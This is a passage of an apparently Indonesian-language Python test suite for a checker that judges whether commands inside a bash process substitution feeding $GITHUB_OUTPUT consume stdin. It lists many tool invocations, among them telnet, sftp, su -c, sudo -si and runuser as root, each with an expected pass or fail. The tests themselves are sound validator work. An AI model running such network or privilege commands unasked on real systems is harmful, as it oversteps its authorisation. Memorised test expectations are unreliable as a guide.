                        'telnet -: open gagal lalu proses keluar, tanpa baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346015',
                        '> >(telnet -l user host; cat >> "$GITHUB_OUTPUT")',
                        'telnet -l user host: opsi bernilai lalu stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346016',
                        '> >(telnet --help; cat >> "$GITHUB_OUTPUT")',
                        'telnet --help: bantuan, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346017',
                        '> >(fzf; cat >> "$GITHUB_OUTPUT")',
                        'fzf telanjang: baca daftar dari stdin bila dipipa: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346018',
                        '> >(fzf --filter x; cat >> "$GITHUB_OUTPUT")',
                        'fzf --filter x: saring stdin lalu keluar: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346019',
                        '> >(fzf -f x; cat >> "$GITHUB_OUTPUT")',
                        'fzf -f x: filter pendek, baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346020',
                        '> >(fzf --query foo; cat >> "$GITHUB_OUTPUT")',
                        'fzf --query foo: kueri awal, daftar tetap dari stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346021',
                        '> >(fzf -; cat >> "$GITHUB_OUTPUT")',
                        'fzf -: posisi tak terdokumentasi, vonis konservatif terbuka: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346022',
                        '> >(fzf --help; cat >> "$GITHUB_OUTPUT")',
                        'fzf --help: bantuan, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346023',
                        '> >(fzf --man; cat >> "$GITHUB_OUTPUT")',
                        'fzf --man: cetak man lalu keluar: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346024',
                        '> >(fzf --query --help; cat >> "$GITHUB_OUTPUT")',
                        'fzf --query --help: "--help" adalah nilai --query, fzf baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346025',
                        '> >(delta; cat >> "$GITHUB_OUTPUT")',
                        'delta telanjang: mode default baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346026',
                        '> >(delta -; cat >> "$GITHUB_OUTPUT")',
                        'delta -: satu posisi, mode default baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346027',
                        '> >(delta a.txt; cat >> "$GITHUB_OUTPUT")',
                        'delta a.txt: satu berkas, mode default baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346028',
                        '> >(delta a.txt b.txt; cat >> "$GITHUB_OUTPUT")',
                        'delta a.txt b.txt: dua berkas, diff subcommand tanpa stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346029',
                        '> >(delta --config a.txt b.txt; cat >> "$GITHUB_OUTPUT")',
                        'delta --config a.txt b.txt: --config menelan a.txt, sisa 1 posisi: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346030',
                        '> >(delta --help; cat >> "$GITHUB_OUTPUT")',
                        'delta --help: bantuan, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346031',
                        '> >(delta -h; cat >> "$GITHUB_OUTPUT")',
                        'delta -h: bantuan huruf, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346032',
                        '> >(delta --show-config; cat >> "$GITHUB_OUTPUT")',
                        'delta --show-config: cetak config lalu keluar: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346033',
                        '> >(delta --config --help; cat >> "$GITHUB_OUTPUT")',
                        'delta --config --help: "--help" adalah nilai --config, delta baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346034',
                        '> >(sftp; cat >> "$GITHUB_OUTPUT")',
                        'sftp telanjang: kontrol, tetap menguras: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346035',
                        '> >(sftp -b - host; cat >> "$GITHUB_OUTPUT")',
                        'sftp -b - host: kontrol, batch dari stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346036',
                        '> >(rsync --files-from=-; cat >> "$GITHUB_OUTPUT")',
                        'rsync --files-from=-: kontrol, daftar dari stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346037',
                        '> >(scp -; cat >> "$GITHUB_OUTPUT")',
                        'scp -: kontrol, "-" bukan stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346038',
                        '> >(just -; cat >> "$GITHUB_OUTPUT")',
                        'just -: kontrol, "-" bukan stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346039',
                        '> >(fd -; cat >> "$GITHUB_OUTPUT")',
                        'fd -: kontrol, "-" bukan stdin: gerbang lolos (Audit 3460)', True)

    skenario_substitusi(tmp, 'sub186',
                        '> >(zip -@; cat >> "$GITHUB_OUTPUT")',
                        'zip -@ tanpa arsip: gerbang lolos (Audit 1094)', True)

    skenario_substitusi(tmp, 'sub187',
                        '> >(rg --files; cat >> "$GITHUB_OUTPUT")',
                        'rg --files: gerbang lolos (Audit 1095)', True)

    skenario_substitusi(tmp, 'sub188',
                        '> >(openssl dgst -sign; cat >> "$GITHUB_OUTPUT")',
                        'opsi menggantung openssl: gerbang lolos (Audit 1096)', True)

    skenario_substitusi(tmp, 'sub189',
                        '> >(sqlite3 -cmd; cat >> "$GITHUB_OUTPUT")',
                        'opsi menggantung sqlite3: gerbang lolos (Audit 1096)', True)

    skenario_substitusi(tmp, 'sub190',
                        '> >(head -n; cat >> "$GITHUB_OUTPUT")',
                        'opsi menggantung head: gerbang lolos (Audit 1096)', True)

    skenario_substitusi(tmp, 'sub191',
                        '> >(sudo -si; cat >> "$GITHUB_OUTPUT")',
                        'sudo -si ditolak: gerbang lolos (Audit 1097)', True)

    skenario_substitusi(tmp, 'sub192',
                        '> >(bunzip2; cat >> "$GITHUB_OUTPUT")',
                        'bunzip2: gerbang gagal (Audit 1098)', False)

    skenario_substitusi(tmp, 'sub193',
                        '> >(bzcat; cat >> "$GITHUB_OUTPUT")',
                        'bzcat: gerbang gagal (Audit 1098)', False)

    skenario_substitusi(tmp, 'sub194',
                        '> >(xzcat; cat >> "$GITHUB_OUTPUT")',
                        'xzcat: gerbang gagal (Audit 1098)', False)

    skenario_substitusi(tmp, 'sub195',
                        '> >(unxz; cat >> "$GITHUB_OUTPUT")',
                        'unxz: gerbang gagal (Audit 1098)', False)

    skenario_substitusi(tmp, 'sub196',
                        '> >(unlzma; cat >> "$GITHUB_OUTPUT")',
                        'unlzma: gerbang gagal (Audit 1098)', False)

    skenario_substitusi(tmp, 'sub197',
                        '> >(cat /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'operand /dev/stdin: gerbang gagal (Audit 1099)', False)

    skenario_substitusi(tmp, 'sub198',
                        '> >(head /dev/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'operand /dev/fd/0: gerbang gagal (Audit 1099)', False)

    skenario_substitusi(tmp, 'sub199',
                        '> >(grep UTUH /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'grep berkas /dev/stdin: gerbang gagal (Audit 1099)', False)

    skenario_substitusi(tmp, 'sub200',
                        '> >(sort --random-source berkas2 -; cat >> "$GITHUB_OUTPUT")',
                        'sort --random-source bernilai: gerbang gagal (Audit 1100)', False)

    skenario_substitusi(tmp, 'sub201',
                        '> >(wc --total -; cat >> "$GITHUB_OUTPUT")',
                        'wc --total bernilai: gerbang gagal (Audit 1100)', False)

    skenario_substitusi(tmp, 'sub202',
                        '> >(fmt -p x -; cat >> "$GITHUB_OUTPUT")',
                        'fmt -p bernilai: gerbang gagal (Audit 1100)', False)

    skenario_substitusi(tmp, 'sub203',
                        '> >(basenc; cat >> "$GITHUB_OUTPUT")',
                        'basenc polos galat: gerbang lolos (Audit 1101)', True)

    skenario_substitusi(tmp, 'sub204',
                        '> >(basenc --base64; cat >> "$GITHUB_OUTPUT")',
                        'basenc bermode: gerbang gagal (Audit 1101)', False)

    skenario_substitusi(tmp, 'sub205',
                        '> >(cat --version; cat >> "$GITHUB_OUTPUT")',
                        'cat --version informasional: gerbang lolos (Audit 1102)', True)

    skenario_substitusi(tmp, 'sub206',
                        '> >(sort --help; cat >> "$GITHUB_OUTPUT")',
                        'sort --help informasional: gerbang lolos (Audit 1102)', True)

    skenario_substitusi(tmp, 'sub207',
                        '> >(iconv -l; cat >> "$GITHUB_OUTPUT")',
                        'iconv -l informasional: gerbang lolos (Audit 1102)', True)

    skenario_substitusi(tmp, 'sub208',
                        '> >(grep -f - berkas; cat >> "$GITHUB_OUTPUT")',
                        "grep -f '-' beroperand: gerbang gagal (Audit 1103)", False)

    skenario_substitusi(tmp, 'sub209',
                        '> >(sed -f - berkas; cat >> "$GITHUB_OUTPUT")',
                        "sed -f '-' beroperand: gerbang gagal (Audit 1103)", False)

    skenario_substitusi(tmp, 'sub210',
                        '> >(awk -f - berkas; cat >> "$GITHUB_OUTPUT")',
                        "awk -f '-' beroperand: gerbang gagal (Audit 1103)", False)

    skenario_substitusi(tmp, 'sub211',
                        '> >(jq -f -; cat >> "$GITHUB_OUTPUT")',
                        "jq -f '-' ditolak: gerbang lolos (Audit 1103)", True)

    skenario_substitusi(tmp, 'sub212',
                        '> >(openssl base64; cat >> "$GITHUB_OUTPUT")',
                        'openssl base64: gerbang gagal (Audit 1104)', False)

    skenario_substitusi(tmp, 'sub213',
                        '> >(openssl smime -encrypt sert.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl smime: gerbang gagal (Audit 1104)', False)

    skenario_substitusi(tmp, 'sub214',
                        '> >(openssl passwd -stdin; cat >> "$GITHUB_OUTPUT")',
                        'openssl passwd -stdin: gerbang gagal (Audit 1104)', False)

    skenario_substitusi(tmp, 'sub215',
                        '> >(openssl pkeyutl -inkey kunci.pem -sign; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkeyutl: gerbang gagal (Audit 1104)', False)

    skenario_substitusi(tmp, 'sub216',
                        '> >(openssl x509; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509 tanpa -in: gerbang gagal (Audit 1105)', False)

    skenario_substitusi(tmp, 'sub217',
                        '> >(gpg --batch --import; cat >> "$GITHUB_OUTPUT")',
                        'gpg --import: gerbang gagal (Audit 1106)', False)

    skenario_substitusi(tmp, 'sub218',
                        '> >(gpg --batch --dearmor; cat >> "$GITHUB_OUTPUT")',
                        'gpg --dearmor: gerbang gagal (Audit 1106)', False)

    skenario_substitusi(tmp, 'sub219',
                        '> >(gpg --batch --print-md SHA256; cat >> "$GITHUB_OUTPUT")',
                        'gpg --print-md: gerbang gagal (Audit 1106)', False)

    skenario_substitusi(tmp, 'sub3304',
                        '> >(gpg; cat >> "$GITHUB_OUTPUT")',
                        'gpg tanpa modus: mode tebak, baca stdin: gerbang gagal (Audit 3286)', False)

    skenario_substitusi(tmp, 'sub3304b',
                        '> >(gpg --batch; cat >> "$GITHUB_OUTPUT")',
                        'gpg --batch tanpa modus: mode tebak, baca stdin: gerbang gagal (Audit 3286)', False)

    skenario_substitusi(tmp, 'sub3304c',
                        '> >(gpg --store; cat >> "$GITHUB_OUTPUT")',
                        'gpg --store: mode tebak, baca stdin: gerbang gagal (Audit 3286)', False)

    skenario_substitusi(tmp, 'sub3304d',
                        '> >(gpg --show-session-key; cat >> "$GITHUB_OUTPUT")',
                        'gpg --show-session-key: mode tebak, baca stdin: gerbang gagal (Audit 3286)', False)

    skenario_substitusi(tmp, 'sub3304e',
                        '> >(gpg --import-ownertrust; cat >> "$GITHUB_OUTPUT")',
                        'gpg --import-ownertrust: mode tebak, baca stdin: gerbang gagal (Audit 3286)', False)

    skenario_substitusi(tmp, 'sub3304f',
                        '> >(gpg --list-keys; cat >> "$GITHUB_OUTPUT")',
                        'gpg --list-keys: kontrol, tak baca stdin: gerbang lolos (Audit 3286)', True)

    skenario_substitusi(tmp, 'sub220',
                        '> >(strace cat; cat >> "$GITHUB_OUTPUT")',
                        'strace pembungkus: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub221',
                        '> >(strace -f -o jejak cat; cat >> "$GITHUB_OUTPUT")',
                        'strace beropsi: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub3235',
                        '> >(systemd-cat --stderr-priority err cat; cat >> "$GITHUB_OUTPUT")',
                        'systemd-cat --stderr-priority err cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235b',
                        '> >(strace -P /tmp/out cat; cat >> "$GITHUB_OUTPUT")',
                        'strace -P /tmp/out cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235c',
                        '> >(strace -S time cat; cat >> "$GITHUB_OUTPUT")',
                        'strace -S time cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235d',
                        '> >(strace --inject open:retval=0 cat; cat >> "$GITHUB_OUTPUT")',
                        'strace --inject open:retval=0 cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235e',
                        '> >(strace --fault open:error=ENOENT cat; cat >> "$GITHUB_OUTPUT")',
                        'strace --fault open:error=ENOENT cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235f',
                        '> >(strace --syscall-limit 100 cat; cat >> "$GITHUB_OUTPUT")',
                        'strace --syscall-limit 100 cat: gerbang gagal (Audit 3235)', False)

    skenario_substitusi(tmp, 'sub3235g',
                        '> >(strace --sort-by time cat; cat >> "$GITHUB_OUTPUT")',
                        'strace --sort-by bukan opsi (hanya --summary-sort-by): gerbang lolos (Audit 3235)', True)

    skenario_substitusi(tmp, 'sub3235h',
                        '> >(unshare --pid-file /tmp/pid --mount sh; cat >> "$GITHUB_OUTPUT")',
                        'unshare --pid-file bukan opsi (util-linux 2.39.3): gerbang lolos (Audit 3235)', True)

    skenario_substitusi(tmp, 'sub222',
                        '> >(dbus-run-session cat; cat >> "$GITHUB_OUTPUT")',
                        'dbus-run-session: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub223',
                        '> >(runuser -u root -- cat; cat >> "$GITHUB_OUTPUT")',
                        'runuser: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub224',
                        '> >(su -c cat; cat >> "$GITHUB_OUTPUT")',
                        'su -c string: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub225',
                        '> >(sg root -c cat; cat >> "$GITHUB_OUTPUT")',
                        'sg -c string: gerbang gagal (Audit 1107)', False)

    skenario_substitusi(tmp, 'sub226',
                        '> >(vi berkas; cat >> "$GITHUB_OUTPUT")',
                        'vi beroperand: gerbang gagal (Audit 1108)', False)

    skenario_substitusi(tmp, 'sub227',
                        '> >(view berkas; cat >> "$GITHUB_OUTPUT")',
                        'view beroperand: gerbang gagal (Audit 1108)', False)

    skenario_substitusi(tmp, 'sub228',
                        '> >(ex; cat >> "$GITHUB_OUTPUT")',
                        'ex polos: gerbang gagal (Audit 1108)', False)

    skenario_substitusi(tmp, 'sub229',
                        '> >(less -p UTUH; cat >> "$GITHUB_OUTPUT")',
                        'less -p pola bernilai: gerbang gagal (Audit 1109)', False)

    skenario_substitusi(tmp, 'sub230',
                        '> >(comm --output-delimiter - berkas berkas2; cat >> "$GITHUB_OUTPUT")',
                        "comm --output-delimiter '-': gerbang lolos (Audit 1110)", True)

    skenario_substitusi(tmp, 'sub231',
                        '> >(du --files0-from=-; cat >> "$GITHUB_OUTPUT")',
                        'du --files0-from=-: gerbang gagal (Audit 1111)', False)

    skenario_substitusi(tmp, 'sub232',
                        '> >(find -files0-from - -maxdepth 0; cat >> "$GITHUB_OUTPUT")',
                        'find -files0-from: gerbang gagal (Audit 1111)', False)

    skenario_substitusi(tmp, 'sub233',
                        '> >(wall; cat >> "$GITHUB_OUTPUT")',
                        'wall polos: gerbang gagal (Audit 1112)', False)

    skenario_substitusi(tmp, 'sub234',
                        '> >(c++filt; cat >> "$GITHUB_OUTPUT")',
                        'c++filt polos: gerbang gagal (Audit 1112)', False)

    skenario_substitusi(tmp, 'sub235',
                        '> >(addr2line -e /usr/bin/cat; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -e: gerbang gagal (Audit 1112)', False)

    skenario_substitusi(tmp, 'sub236',
                        '> >(dig -f -; cat >> "$GITHUB_OUTPUT")',
                        "dig -f '-': gerbang gagal (Audit 1112)", False)

    skenario_substitusi(tmp, 'sub237',
                        '> >(nslookup; cat >> "$GITHUB_OUTPUT")',
                        'nslookup polos: gerbang gagal (Audit 1112)', False)

    skenario_substitusi(tmp, 'sub238',
                        '> >(original-awk \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'original-awk: gerbang gagal (Audit 1113)', False)

    skenario_substitusi(tmp, 'sub239',
                        '> >(perl; cat >> "$GITHUB_OUTPUT")',
                        'perl telanjang: gerbang gagal (Audit 1119)', False)

    skenario_substitusi(tmp, 'sub240',
                        '> >(perl -w; cat >> "$GITHUB_OUTPUT")',
                        'perl -w: gerbang gagal (Audit 1119)', False)

    skenario_substitusi(tmp, 'sub241',
                        '> >(perl skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl berkas skrip: gerbang lolos (Audit 1119)', True)

    skenario_substitusi(tmp, 'sub242',
                        '> >(perl -e print; cat >> "$GITHUB_OUTPUT")',
                        'perl -e: gerbang lolos (Audit 1119)', True)

    skenario_substitusi(tmp, 'sub243',
                        '> >(tar t; cat >> "$GITHUB_OUTPUT")',
                        'tar t tanpa -f: gerbang gagal (Audit 1120)', False)

    skenario_substitusi(tmp, 'sub244',
                        '> >(tar x; cat >> "$GITHUB_OUTPUT")',
                        'tar x tanpa -f: gerbang gagal (Audit 1120)', False)

    skenario_substitusi(tmp, 'sub245',
                        '> >(tar tf contoh.tar; cat >> "$GITHUB_OUTPUT")',
                        'tar tf berarsip: gerbang lolos (Audit 1120)', True)

    skenario_substitusi(tmp, 'sub246',
                        '> >(tar c; cat >> "$GITHUB_OUTPUT")',
                        'tar c tanpa operand: gerbang lolos (Audit 1120)', True)

    skenario_substitusi(tmp, 'sub247',
                        '> >(unshare -r; cat >> "$GITHUB_OUTPUT")',
                        'unshare tanpa perintah: gerbang gagal (Audit 1121)', False)

    skenario_substitusi(tmp, 'sub248',
                        '> >(chroot /baru; cat >> "$GITHUB_OUTPUT")',
                        'chroot tanpa perintah: gerbang gagal (Audit 1121)', False)

    skenario_substitusi(tmp, 'sub249',
                        '> >(unshare -r cat berkas; cat >> "$GITHUB_OUTPUT")',
                        'unshare berperintah: gerbang lolos (Audit 1121)', True)

    skenario_substitusi(tmp, 'sub250',
                        '> >(expect; cat >> "$GITHUB_OUTPUT")',
                        'expect telanjang: gerbang gagal (Audit 1122)', False)

    skenario_substitusi(tmp, 'sub251',
                        '> >(expect -f -; cat >> "$GITHUB_OUTPUT")',
                        'expect -f -: gerbang gagal (Audit 1122)', False)

    skenario_substitusi(tmp, 'sub252',
                        '> >(expect -f skrip.exp; cat >> "$GITHUB_OUTPUT")',
                        'expect -f berkas: gerbang lolos (Audit 1122)', True)

    skenario_substitusi(tmp, 'sub253',
                        '> >(gpg --verify; cat >> "$GITHUB_OUTPUT")',
                        'gpg --verify: gerbang gagal (Audit 1123)', False)

    skenario_substitusi(tmp, 'sub254',
                        '> >(gpg --verify berkas.sig; cat >> "$GITHUB_OUTPUT")',
                        'gpg --verify beroperand: gerbang lolos (Audit 1123)', True)

    skenario_substitusi(tmp, 'sub255',
                        '> >(git stripspace; cat >> "$GITHUB_OUTPUT")',
                        'git stripspace: gerbang gagal (Audit 1124)', False)

    skenario_substitusi(tmp, 'sub256',
                        '> >(git patch-id; cat >> "$GITHUB_OUTPUT")',
                        'git patch-id: gerbang gagal (Audit 1124)', False)

    skenario_substitusi(tmp, 'sub257',
                        '> >(git mktag; cat >> "$GITHUB_OUTPUT")',
                        'git mktag: gerbang gagal (Audit 1124)', False)

    skenario_substitusi(tmp, 'sub258',
                        '> >(git update-index --index-info; cat >> "$GITHUB_OUTPUT")',
                        'git update-index --index-info: gerbang gagal (Audit 1124)', False)

    skenario_substitusi(tmp, 'sub259',
                        '> >(git index-pack --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git index-pack --stdin: gerbang gagal (Audit 1124)', False)

    skenario_substitusi(tmp, 'sub260',
                        '> >(git index-pack berkas.pack; cat >> "$GITHUB_OUTPUT")',
                        'git index-pack beroperand: gerbang lolos (Audit 1124)', True)

    skenario_substitusi(tmp, 'sub261',
                        '> >(numfmt --from auto; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --from: gerbang gagal (Audit 1125)', False)

    skenario_substitusi(tmp, 'sub262',
                        '> >(numfmt --to si; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --to: gerbang gagal (Audit 1125)', False)

    skenario_substitusi(tmp, 'sub263',
                        '> >(numfmt --from-unit 1000; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --from-unit: gerbang gagal (Audit 1125)', False)

    skenario_substitusi(tmp, 'sub264',
                        '> >(numfmt berkas; cat >> "$GITHUB_OUTPUT")',
                        'numfmt beroperand: gerbang lolos (Audit 1125)', True)

    skenario_substitusi(tmp, 'sub265',
                        '> >(jq --indent 2 .; cat >> "$GITHUB_OUTPUT")',
                        'jq --indent: gerbang gagal (Audit 1126)', False)

    skenario_substitusi(tmp, 'sub266',
                        '> >(jq . berkas.json; cat >> "$GITHUB_OUTPUT")',
                        'jq beroperand: gerbang lolos (Audit 1126)', True)

    skenario_substitusi(tmp, 'sub267',
                        '> >(grep --exclude-from daftar pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --exclude-from: gerbang gagal (Audit 1127)', False)

    skenario_substitusi(tmp, 'sub268',
                        '> >(grep --label nama pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --label: gerbang gagal (Audit 1127)', False)

    skenario_substitusi(tmp, 'sub269',
                        '> >(grep --exclude x pola berkas; cat >> "$GITHUB_OUTPUT")',
                        'grep beroperand berkas: gerbang lolos (Audit 1127)', True)

    skenario_substitusi(tmp, 'sub270',
                        '> >(openssl crl; cat >> "$GITHUB_OUTPUT")',
                        'openssl crl: gerbang gagal (Audit 1128)', False)

    skenario_substitusi(tmp, 'sub271',
                        '> >(openssl pkcs7; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkcs7: gerbang gagal (Audit 1128)', False)

    skenario_substitusi(tmp, 'sub272',
                        '> >(openssl verify; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify: gerbang gagal (Audit 1128)', False)

    skenario_substitusi(tmp, 'sub273',
                        '> >(openssl verify sert.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify beroperand: gerbang lolos (Audit 1128)', True)

    skenario_substitusi(tmp, 'sub274',
                        '> >(openssl crl -in berkas.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl crl -in: gerbang lolos (Audit 1128)', True)

    skenario_substitusi(tmp, 'sub275',
                        '> >(openssl dgst -sha256 -mac hmac -macopt key:abc; cat >> "$GITHUB_OUTPUT")',
                        'dgst -mac: gerbang gagal (Audit 1129)', False)

    skenario_substitusi(tmp, 'sub276',
                        '> >(openssl dgst -sha256 berkas; cat >> "$GITHUB_OUTPUT")',
                        'dgst beroperand: gerbang lolos (Audit 1129)', True)

    skenario_substitusi(tmp, 'sub277',
                        '> >(zip -@ -; cat >> "$GITHUB_OUTPUT")',
                        'zip -@ -: gerbang gagal (Audit 1130)', False)

    skenario_substitusi(tmp, 'sub278',
                        '> >(zip - -@; cat >> "$GITHUB_OUTPUT")',
                        'zip - -@: gerbang gagal (Audit 1130)', False)

    skenario_substitusi(tmp, 'sub280',
                        '> >(patch -i-; cat >> "$GITHUB_OUTPUT")',
                        'patch -i-: gerbang gagal (Audit 1131)', False)

    skenario_substitusi(tmp, 'sub281',
                        '> >(patch -i tambal.patch; cat >> "$GITHUB_OUTPUT")',
                        'patch -i berkas: gerbang lolos (Audit 1131)', True)

    skenario_substitusi(tmp, 'sub282',
                        '> >(addr2line --target elf64-x86-64 -e /bin/true; cat >> "$GITHUB_OUTPUT")',
                        'addr2line --target: gerbang gagal (Audit 1132)', False)

    skenario_substitusi(tmp, 'sub283',
                        '> >(addr2line -e /bin/true 0x1234; cat >> "$GITHUB_OUTPUT")',
                        'addr2line beralamat: gerbang lolos (Audit 1132)', True)

    skenario_substitusi(tmp, 'sub284',
                        '> >(diff --label \'<a>\' --label \'<b>\' berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'diff label berkutip <: gerbang gagal (Audit 1133)', False)

    skenario_substitusi(tmp, 'sub285',
                        '> >(diff berkas.txt berkas2.txt; cat >> "$GITHUB_OUTPUT")',
                        'diff dua berkas: gerbang lolos (Audit 1133)', True)

    skenario_substitusi(tmp, 'sub286',
                        '> >(xargs -a - echo; cat >> "$GITHUB_OUTPUT")',
                        'xargs -a -: gerbang gagal (Audit 1134)', False)

    skenario_substitusi(tmp, 'sub287',
                        '> >(xargs -a daftar echo; cat >> "$GITHUB_OUTPUT")',
                        'xargs -a berkas: gerbang lolos (Audit 1134)', True)

    skenario_substitusi(tmp, 'sub288',
                        '> >(openssl dgst - -sign; cat >> "$GITHUB_OUTPUT")',
                        'dgst opsi menggantung: gerbang lolos (Audit 1135)', True)

    skenario_substitusi(tmp, 'sub289',
                        '> >(comm - --output-delimiter; cat >> "$GITHUB_OUTPUT")',
                        'comm opsi menggantung: gerbang lolos (Audit 1135)', True)

    skenario_substitusi(tmp, 'sub290',
                        '> >(gpg --print-md --homedir; cat >> "$GITHUB_OUTPUT")',
                        'gpg opsi menggantung: gerbang lolos (Audit 1135)', True)

    skenario_substitusi(tmp, 'sub291',
                        '> >(openssl dgst -; cat >> "$GITHUB_OUTPUT")',
                        'dgst - kontrol: gerbang gagal (Audit 1135)', False)

    skenario_substitusi(tmp, 'sub292',
                        '> >(vim --help; cat >> "$GITHUB_OUTPUT")',
                        'vim --help: gerbang lolos (Audit 1136)', True)

    skenario_substitusi(tmp, 'sub293',
                        '> >(sqlite3 --version; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 --version: gerbang lolos (Audit 1136)', True)

    skenario_substitusi(tmp, 'sub294',
                        '> >(patch --help; cat >> "$GITHUB_OUTPUT")',
                        'patch --help: gerbang lolos (Audit 1136)', True)

    skenario_substitusi(tmp, 'sub295',
                        '> >(openssl x509 -help; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509 -help: gerbang lolos (Audit 1136)', True)

    skenario_substitusi(tmp, 'sub296',
                        '> >(vim; cat >> "$GITHUB_OUTPUT")',
                        'vim telanjang kontrol: gerbang gagal (Audit 1136)', False)

    skenario_substitusi(tmp, 'sub297',
                        '> >(basenc --base64 berkas; cat >> "$GITHUB_OUTPUT")',
                        'basenc beroperand: gerbang lolos (Audit 1137)', True)

    skenario_substitusi(tmp, 'sub298',
                        '> >(basenc --base64; cat >> "$GITHUB_OUTPUT")',
                        'basenc polos bermode: gerbang gagal (Audit 1137)', False)

    skenario_substitusi(tmp, 'sub299',
                        '> >(basenc --base64 -; cat >> "$GITHUB_OUTPUT")',
                        'basenc operand -: gerbang gagal (Audit 1137)', False)

    skenario_substitusi(tmp, 'sub300',
                        '> >(sed -i s/a/b/; cat >> "$GITHUB_OUTPUT")',
                        'sed -i tanpa berkas: gerbang lolos (Audit 1138)', True)

    skenario_substitusi(tmp, 'sub301',
                        '> >(sed -i s/a/b/ berkas; cat >> "$GITHUB_OUTPUT")',
                        'sed -i berberkas: gerbang lolos (Audit 1138)', True)

    skenario_substitusi(tmp, 'sub302',
                        '> >(sed s/a/b/; cat >> "$GITHUB_OUTPUT")',
                        'sed polos kontrol: gerbang gagal (Audit 1138)', False)

    skenario_substitusi(tmp, 'sub303',
                        '> >(sort --files0-from=daftar; cat >> "$GITHUB_OUTPUT")',
                        'sort --files0-from berkas: gerbang lolos (Audit 1139)', True)

    skenario_substitusi(tmp, 'sub304',
                        '> >(wc --files0-from daftar; cat >> "$GITHUB_OUTPUT")',
                        'wc --files0-from berkas: gerbang lolos (Audit 1139)', True)

    skenario_substitusi(tmp, 'sub305',
                        '> >(sort --files0-from=-; cat >> "$GITHUB_OUTPUT")',
                        'sort --files0-from=-: gerbang gagal (Audit 1139)', False)

    skenario_substitusi(tmp, 'sub306',
                        '> >(su -mc \'sort berkas\'; cat >> "$GITHUB_OUTPUT")',
                        'su -mc sort: gerbang lolos (Audit 1140)', True)

    skenario_substitusi(tmp, 'sub307',
                        '> >(su -mc \'cat\'; cat >> "$GITHUB_OUTPUT")',
                        'su -mc cat: gerbang gagal (Audit 1140)', False)

    skenario_substitusi(tmp, 'sub308',
                        '> >(su -c \'sort berkas\'; cat >> "$GITHUB_OUTPUT")',
                        'su -c sort kontrol: gerbang lolos (Audit 1140)', True)

    skenario_substitusi(tmp, 'sub309',
                        '> >(uniq --group berkas; cat >> "$GITHUB_OUTPUT")',
                        'uniq --group beroperand: gerbang lolos (Audit 1141)', True)

    skenario_substitusi(tmp, 'sub310',
                        '> >(uniq --group; cat >> "$GITHUB_OUTPUT")',
                        'uniq --group polos: gerbang gagal (Audit 1141)', False)

    skenario_substitusi(tmp, 'sub311',
                        '> >(expect -c \'puts x\' -f -; cat >> "$GITHUB_OUTPUT")',
                        "expect -c 'puts x' -f -: gerbang gagal (Audit 1145)", False)

    skenario_substitusi(tmp, 'sub312',
                        '> >(expect -c \'puts x\'; cat >> "$GITHUB_OUTPUT")',
